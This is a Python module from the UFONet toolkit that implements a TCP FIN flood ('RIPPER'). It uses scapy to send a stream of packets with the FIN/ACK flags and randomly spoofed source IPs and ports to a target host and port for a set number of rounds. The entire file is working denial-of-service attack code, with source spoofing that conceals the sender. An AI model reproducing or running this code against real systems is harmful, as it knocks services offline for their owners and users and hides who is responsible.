#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet TCP FIN flood (RIPPER) - variant of UFOACK/UFORST with FIN flag
def randIP():
    return ".".join(map(str, (random.randint(0,255) for _ in range(4))))

def randInt():
    return random.randint(1, 65535)

def ripperize(ip, sport, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for i in range(int(rounds)):
            cfg.pace()
            n += 1
            try:
                src_ip = randIP()
                src_port = randInt()
                seq = randInt()
                packet = IP(src=src_ip, dst=ip) / TCP(sport=src_port, dport=sport, flags='FA', seq=seq)
                send(packet, verbose=0)
                print("[Info] [AI] [RIPPER] FIN flux ["+str(n)+"] from ["+src_ip+"] -> [HIT!]")
            except Exception:
                print("[Error] [AI] [RIPPER] Failed FIN flux ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [RIPPER] Failing to engage... -> Is still target online? -> [Checking!]")

class FINFLOOD(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] TCP FIN flood (RIPPER) is ready to fire: [", rounds, "fluxes ]")
        target, port = target_host_port(target)
        if '/' in target:
            target = target.split('/', 1)[0]
        if ':' in target:
            target, _p = target.rsplit(':', 1)
            try:
                port = int(_p)
            except Exception:
                pass
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [RIPPER] " + str(_gate))
            return
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [RIPPER] Targeting 'localhost' -> [OK!]\n")
        ripperize(ip, port, rounds, cfg)
